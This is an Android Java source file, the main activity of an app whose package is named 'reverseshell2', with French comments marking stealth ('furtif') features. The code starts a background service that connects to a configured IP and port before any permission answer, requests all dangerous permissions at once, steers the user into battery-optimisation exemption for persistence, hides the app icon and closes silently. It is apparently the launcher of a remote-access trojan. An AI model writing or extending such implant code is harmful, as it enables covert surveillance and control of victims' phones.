package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";

    private static final String PREFS_NAME = "ebola_prefs";
    // [FIX v11] nouvelle cle : les installs v10 qui avaient pose l'ancien flag
    // sans afficher le dialogue (finish() immediat) doivent pouvoir le revoir.
    private static final String KEY_BATTERY_ASKED = "battery_exemption_asked_v2";
    private static final int REQ_BATTERY = 202;
    private boolean serviceStarted = false;
    private boolean finishedAfterStart = false;

    // [v9] Gestion centralisee dans PermissionManager :
    //  - Android < 6.0 : permissions accordees a l'installation, aucune demande ;
    //  - Android >= 6.0 : un seul appel regroupant toutes les permissions
    //    dangereuses manquantes, jamais redemande ensuite (flag persistant) ;
    //  - un refus ne bloque jamais l'app : seules les fonctionnalites concernees
    //    renvoient une erreur explicite.
    // [FURTIF v5] Conserve : liste reduite au strict necessaire, aucun ecran
    // systeme supplementaire (batterie/overlay/accessibilite/toast).

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);
        TcpClient.trace(this, "act_create");

        // [FIX] demarre mainService tout de suite : la connexion ne depend plus
        // de la reponse aux dialogues de permissions.
        startServiceNow();

        if (PermissionManager.checkAndRequestAllPermissions(
                this, PermissionManager.DANGEROUS_PERMISSIONS)) {
            return;
        }
        proceedAfterPermissions();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        PermissionManager.onRequestPermissionsResult(this, requestCode, permissions, grantResults);
        if (requestCode == PermissionManager.REQUEST_CODE) {
            proceedAfterPermissions();
        }
    }

    /** [FIX v11] enchaine permission runtime puis exemption batterie, sans fermer
     *  l'activite tant que le dialogue systeme batterie est affiche. */
    private void proceedAfterPermissions() {
        if (requestBatteryExemptionOnce()) {
            return;
        }
        finishAfterStart();
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_BATTERY) {
            TcpClient.trace(this, "batt_ret");
            finishAfterStart();
        }
    }

    /** Lance mainService (foreground) une seule fois. */
    private void startServiceNow() {
        if (serviceStarted) {
            return;
        }
        serviceStarted = true;
        Intent serviceIntent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, serviceIntent);
        } catch (Throwable t) {
            Log.e(TAG, "startForegroundService error", t);
            try {
                context.startService(serviceIntent);
            } catch (Throwable t2) {
                Log.e(TAG, "startService error", t2);
            }
        }
    }

    /** Masque l'icone si configure puis ferme l'activite sans animation. */
    private void finishAfterStart() {
        if (finishedAfterStart) {
            return;
        }
        finishedAfterStart = true;
        TcpClient.trace(this, "act_finish");
        startServiceNow();
        if (config.icon) {
            try {
                new functions(activity).hideAppIcon(context);
            } catch (Throwable t) {
                Log.e(TAG, "hideAppIcon error", t);
            }
        }
        finish();
        overridePendingTransition(0, 0);
    }

    /** [FIX v10/v11] demande une seule fois l'exemption batterie (Android 6+).
     *  Le dialogue est lance en startActivityForResult et l'activite reste
     *  ouverte jusqu'a sa fermeture (sinon le finish() immediat peut empecher
     *  l'affichage du dialogue systeme sur certains ROM). */
    private boolean requestBatteryExemptionOnce() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M) {
            return false;
        }
        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName())) {
                return false;
            }
            SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
            if (prefs.getBoolean(KEY_BATTERY_ASKED, false)) {
                return false;
            }
            // 1) dialogue direct "Autoriser l'application a ignorer l'optimisation"
            Intent direct = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
            direct.setData(Uri.parse("package:" + getPackageName()));
            if (tryLaunchBattery(direct, "batt_prompt")) {
                prefs.edit().putBoolean(KEY_BATTERY_ASKED, true).apply();
                return true;
            }
            // 2) repli : liste systeme des applications a ne pas optimiser
            Intent list = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
            if (tryLaunchBattery(list, "batt_prompt_list")) {
                prefs.edit().putBoolean(KEY_BATTERY_ASKED, true).apply();
                return true;
            }
            // 3) repli : details de l'application (Batterie / Arriere-plan)
            Intent details = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            details.setData(Uri.parse("package:" + getPackageName()));
            if (tryLaunchBattery(details, "batt_prompt_app")) {
                prefs.edit().putBoolean(KEY_BATTERY_ASKED, true).apply();
                return true;
            }
        } catch (Throwable t) {
            Log.w(TAG, "Demande exemption batterie impossible: " + t);
        }
        return false;
    }

    private boolean tryLaunchBattery(Intent intent, String traceTag) {
        try {
            startActivityForResult(intent, REQ_BATTERY);
            TcpClient.trace(this, traceTag);
            return true;
        } catch (Throwable t) {
            Log.w(TAG, "Intent " + intent.getAction() + " indisponible: " + t);
            return false;
        }
    }

    @Override
    protected void onDestroy() {
        TcpClient.trace(this, "act_destroy");
        // Si l'activite est fermee sans reponse (bouton retour...), le service
        // demarre quand meme pour ne pas laisser l'app inactive.
        if (!serviceStarted) {
            startServiceNow();
        }
        super.onDestroy();
    }
}
